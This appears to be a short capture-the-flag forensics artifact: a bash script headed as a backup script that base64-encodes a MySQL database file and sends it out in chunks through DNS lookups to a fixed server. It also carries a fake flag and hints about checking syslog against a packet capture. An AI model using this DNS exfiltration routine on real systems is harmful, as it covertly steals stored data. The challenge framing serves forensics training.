#!/bin/bash
# Backup script - DO NOT MODIFY
# Last modified: 2026-04-09 23:47:12

# Fake flag in comments
# CYSA{deleted_file_fake_flag_lol}

# Real exfiltration script
EXFIL_SERVER="192.168.1.100"
EXFIL_PORT="443"
DATA_FILE="/var/lib/mysql/ghostmantis.db"
ENCODED=$(cat $DATA_FILE | base64 -w 0)

# Split into DNS chunks
for i in $(seq 0 63 $((${#ENCODED} - 1))); do
    chunk=${ENCODED:$i:64}
    nslookup "$chunk.exfil.ghostmantis.local" $EXFIL_SERVER
done

# Stupid hint from attacker
echo "If you're recovering deleted files, you're on the right track... or are you?"
echo "Try checking the syslog timestamps against the PCAP"
